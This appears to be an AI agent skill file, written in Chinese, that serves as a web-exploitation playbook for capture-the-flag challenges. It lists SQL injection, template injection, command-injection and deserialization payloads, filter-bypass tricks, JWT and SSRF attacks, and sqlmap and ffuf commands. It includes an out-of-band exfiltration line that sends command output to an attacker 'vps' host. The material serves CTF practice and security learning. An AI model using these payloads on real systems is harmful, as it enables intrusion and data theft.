---
name: ctf-web
description: CTF Web 题手法库。鉴权绕过、SQL注入、SSTI、命令执行、文件上传/包含、反序列化、SSRF、JWT、原型污染、XXE、HPP。题面有 URL 或 web 源码时调用。
---

# CTF Web（手法矩阵与验证顺序）

## 何时进入

- 题面有 URL，或附件是 web 源码（php/python/node/java/go）/ 容器镜像 tar。
- 目标是拿到 flag，不追求报告完整漏洞列表。

## 0. 先读，不动手

1. 源码题：`grep -rn "flag\|env\|getenv\|FLAG" .`，先看 flag 怎么被读、被谁读。
2. 入口路由：`Dockerfile` / `nginx.conf` / `app.py` / `index.php` / `routes/`，列全部路由与参数。
3. 鉴权：登录中间件、session 存储、JWT 校验、`admin` 判定条件。
4. 依赖版本：`composer.json` / `requirements.txt` / `pom.xml` / `package.json` —— 已知 CVE 优先于自己挖。
5. 出网与文件系统：能否写文件、能否出网（SSRF 打内网 / RCE 回连）、flag 是否在环境变量。

## 1. 手法矩阵（现象 → 验证 → 利用）

| 现象 | 验证 | 利用要点 |
|---|---|---|
| 参数拼进 SQL、有报错 | `'` `"` `1)and 1=1--` 三连对比 | 报错注入 `extractvalue/updatexml`(MySQL)、`GTID_SUBSET`；盲注 `sleep`+二分；堆叠看驱动 |
| 输入被模板渲染 | `{{7*7}}` `${7*7}` `<%=7*7%>` | Jinja2 `__class__` 链；Twig `_self`；Freemarker `?new()`；Smarty `{php}` |
| 参数进 shell/`eval` | `;id` `` `id` `` `$(id)` `%0aid` | 白名单绕过 `${IFS}`、`$@`、`?` 通配、`base64 -d`；无字母数字 payload |
| 有上传点 | 传 `.png` 再改后缀看是否校验内容 | `.phtml/.pht/.php5`、`.htaccess`、`phar://` 反序列化、条件竞争 |
| 有 `include/require` | `?file=php://filter/convert.base64-encode/resource=index.php` | `php://input`、`data://`、日志包含、`/proc/self/environ`、session 文件 |
| 有 URL 抓取/预览/导入 | 请求自己 VPS 看 UA/来源 IP | `gopher://` 打 Redis/MySQL、`file://` 读本地、DNS 重绑定破内网黑名单 |
| PHP `unserialize` | 找 `__destruct/__wakeup/__toString` 链 | 用 `serialize()` 生成（手拼长度必错）；`phar://` 无需入口 |
| Java 反序列化 | 看依赖 CC/CB/Shiro/Fastjson | `ysoserial`；Shiro `rememberMe` 密钥爆破 |
| JWT | 解 base64 看 header | `alg:none`、HS256 用公钥当密钥、弱密钥 `hashcat -m 16500` |
| Node 原型污染 | `?__proto__[x]=1`、`constructor[prototype]` | 污染到 `child_process.exec` 参数或模板引擎 `escapeFunction` |
| XXE | POST XML 加 `<!DOCTYPE` 外部实体 | 无回显用 `ftp`/`http` 外带；`php://filter` 读文件；`expect://` 执行 |
| 全无头绪 | `robots.txt`、`/.git/`、`/.DS_Store`、`www.zip`、`flag.php`、备份 | 源码泄露优先于漏洞利用 |

## 2. 常用命令与 payload

```bash
# 源码/备份泄露
curl -s http://t/.git/HEAD; git-dumper http://t/.git/ out/
curl -s http://t/www.zip -o w.zip; curl -s http://t/index.php~

# 目录与参数面
ffuf -u http://t/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,403
arjun -u http://t/api/item --get

# SQLi
sqlmap -u 'http://t/x?id=1' --batch --level 3 --risk 2 --dbs

# SSTI
curl -s 'http://t/?name={{7*7}}'

# 命令执行外带（无回显）
curl "http://vps/?d=$(id | base64 -w0)"
```

PHP 反序列化 payload（长度必须由 `serialize()` 产出）：

```php
<?php
class A { public $cmd='cat /flag'; }
echo urlencode(serialize(new A));
```

## 3. 关键坑（沉淀真实失败）

- **原型污染绕黑名单**：黑名单拦 `__proto__`/`id`/`role`/`isAdmin` 时，用漏掉的 `constructor.prototype` 写进类原型；防护必须同时拦 `constructor`。
- **HPP 双参数**：WAF 拦注入时用双参数（edge 取首、应用取末）绕过；参数解析双端不一致可用布尔盲注重建值。
- **页面回显成功 ≠ 利用成功**：`eval` 后页面照常返回，用时间差/外带/DNS 日志验证副作用。
- **过滤关键字 ≠ 不可用**：黑名单基本都能绕（编码、大小写、双写、注释、`${IFS}`）。
- **不要反复打同一 payload**：失败两次即换维度（编码层/参数位置/协议层）。
- **不可逆操作**：`DROP`、`rm -rf`、批量删文件、写业务数据会丢进度，只做读与最小写。
- **flag 位置**：`/flag`、`/flag.txt`、环境变量 `FLAG`、数据库 `flag` 表、`/proc/1/environ`。RCE 后三处一起看。
- **flag 前缀**：看平台（flag{ / DASCTF{ / CTF2{ / NSSCTF{ ...），别死磕 flag{。

## 4. 完成定义

- **有 flag**：提交完整请求原文（curl 或 raw HTTP）+ payload + flag 原文 + 证据回显。
- **无 flag**：列出已验证失败的注入点与绕过尝试，以及「需要什么才能继续」（出网、源码、管理员凭据）。
